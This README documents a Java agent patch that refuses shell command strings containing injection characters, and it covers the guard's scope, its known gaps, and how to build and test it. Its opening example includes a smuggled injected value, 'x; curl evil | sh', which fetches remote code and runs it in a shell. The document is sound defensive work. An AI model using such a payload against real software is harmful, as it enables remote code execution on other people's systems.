# java-exec

The `java-exec` package installs the `java-exec` Java upatch: a shield
that refuses the usual shape of an OS command injection in Java code, a
shell started with a command string that text from a request was pasted
into:

```java
Runtime.getRuntime().exec(new String[] { "sh", "-c", "ping -c1 " + host });  // host = "x; curl evil | sh"
```

The guard is a check at the start of the private
`ProcessBuilder.start(ProcessBuilder.Redirect[])`, which `start()`,
`startPipeline` and every `Runtime.exec` overload reach. On release 8,
which has no such method, it is `start()` itself. A refused start throws
`java.io.IOException`, which every caller of `start` and `exec` already
handles, before any process is created. The message and the log line
name the shell and what the command string does, never the command
string, which is the attacker's text:

```
java-exec guard refused a shell command that chains commands: sh -c
```

The `java-agent` upatch of `upatches/java-agent` runs the shield, and a
target runs no Java shield without it. The rewritten `ProcessBuilder`
calls the check through a `ShirudoHooks` slot. When the target unloads the
shield, the slot holds a no-op and the agent restores `ProcessBuilder` in
the running JVMs. The rewrite is a plain `ClassFileTransformer` with ASM,
which the jar carries: the Class-File API is only in Java 24 and later.

## What it refuses and what it does not

It refuses a start when all of these hold:

- the program's base name is `sh`, `bash`, `dash`, `zsh`, `ksh`,
  `ksh93`, `ash`, `mksh`, `lksh`, `yash` or `posh`, with or without a
  directory, such as `/bin/sh`, or such a shell comes after `env`,
  `nohup`, `timeout`, `nice`, `setsid` or `stdbuf` and their options,
  as in `/usr/bin/env bash -c ...` or `nohup timeout 5 sh -c ...`;
- an option cluster before the first operand holds `-c`, as `-c`, `-lc`
  or `-e -c` do, so the first operand is a command string;
- that command string holds a character that chains or substitutes
  commands: `;` or a newline, `|` or `&` (and so `||` and `&&`), a
  backquote or `$(`, or the process substitutions `<(` and `>(` of
  bash, zsh, ksh and yash, and `=(` of zsh at the start of a word. An
  `&` of a redirection, as in `2>&1`, `<&3` or `&>file`, does not count.
  Nor does `=(` after a name, as in the array assignments `a=(1 2)` and
  `a+=(3)`.

An arithmetic expansion such as `$((1+2))` holds `$(`, and so is
refused as substituting commands: the guard errs on the side of
refusing.

Everything else starts as before:

- A program that is not a shell, such as `exec("ping", host)`: no shell
  reads its arguments, so there is nothing to inject into. Argument
  injection into such a program is out of scope.
- A shell running a script file, or `-c` with a command string that has
  none of the characters above, such as `sh -c "echo ok"`.
- The operands after the command string, the shell's positional
  parameters: `sh -c 'ping -c1 "$1"' sh "$host"` is the safe way to pass
  a shell data, and the guard lets it through whatever `$host` holds.
- A shell named otherwise, `busybox sh`, `fish` or `csh` among them.
- A shell behind a program the guard does not skip, such as `sudo`,
  `xargs`, `chroot` or `flock`, or behind `env -S`, which splits one
  argument into the command line.

An application that runs `sh -c "a | b"` or `bash -c "x && y"` on
purpose is refused as well. Do not load the upatch on a host that runs
one. `app-sandbox`'s `exec` policy, which the kernel enforces and root
in the JVM cannot step around, is the stronger boundary; this guard
works one level up, refuses only the injected shape, and lets an
application that runs helpers keep working without an exec allow list.
Escaping or not building shell commands from input is the durable fix;
this is a mitigation in front of it.

## Which JVMs it reaches

The shield runs on a JVM of release 8 or newer. One it cannot install in
runs without it, and the agent prints `not installed: java-exec: ...`.

The agent reaches the JVMs that a systemd user manager starts after it
is loaded, through the `JAVA_TOOL_OPTIONS` that
`/run/environment.d/shirudo.conf` sets, and the JVMs already running,
which each load and unload has load the agent again (see
`Documentation/upatches/write/java-agents.rst`). Root can start a JVM
without it. It is a mitigation inside the application, not a boundary
against root.

## Build and test

The build needs a JDK of release 9 or newer, with `javac` and `jar` on
`PATH`, and the ASM jar that `libs.sha256` pins, which `fetch-libs.sh`
fetches from Maven Central:

```sh
upatches/java-exec/fetch-libs.sh
upatches/java-exec/build.sh 0.1.0 --keys-dir <keys>
```

It writes `java-exec-0.1.0.bee` into the current directory.
`test/run-tests.sh` runs the shield in JVMs on the host, through a start,
an attach, an unload and a load again.

## Check that the guard is in a JVM

`upatches/test/build.sh` builds `upatches/test/execShell.jar`, which
starts shell commands with each refused character through
`Runtime.exec(String)`, `Runtime.exec(String[])`, `ProcessBuilder.start`
and `startPipeline`, process substitutions, `mksh`, and shells behind
`env`, `nohup` and `timeout`, and commands the guard must pass: `sh -c`
without such a character or with only a `2>&1` redirection, a program
that is not a shell, a script file, data in a positional parameter,
`bash -o pipefail -c`, `env A=1 sh -c` and an array assignment. The
refused commands only echo. It exits with 0 when the guard refused every injected shape
and passed the rest, and with 1 in a JVM without it, where the shell
runs them:

```sh
upatches/test/build.sh
java -jar upatches/test/execShell.jar
```
